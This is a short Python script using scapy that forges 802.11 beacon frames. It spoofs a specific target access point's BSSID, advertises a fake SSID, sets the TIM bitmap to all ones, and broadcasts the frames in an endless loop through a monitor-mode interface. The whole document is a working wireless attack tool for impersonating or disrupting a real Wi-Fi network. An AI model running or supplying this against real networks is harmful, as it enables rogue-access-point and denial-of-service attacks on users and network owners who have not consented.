from scapy.all import *

#Target details
target_bssid = 'ac:15:a2:d4:f1:1e'
target_channel = 11

#Fake Beacon Frame
frame = RadioTap() / Dot11(type=0, subtype=8, addr1='ff:ff:ff:ff:ff:ff',
                           addr2=target_bssid, addr3=target_bssid) / \
        Dot11Beacon() / Dot11Elt(ID='SSID', info='FakeAP') / \
        Dot11Elt(ID='TIM', info='\xff') # Set TIM bitmap to FF

#Send the frame
sendp(frame, iface='wlp0s20f3mon', inter=0.1, loop=1)
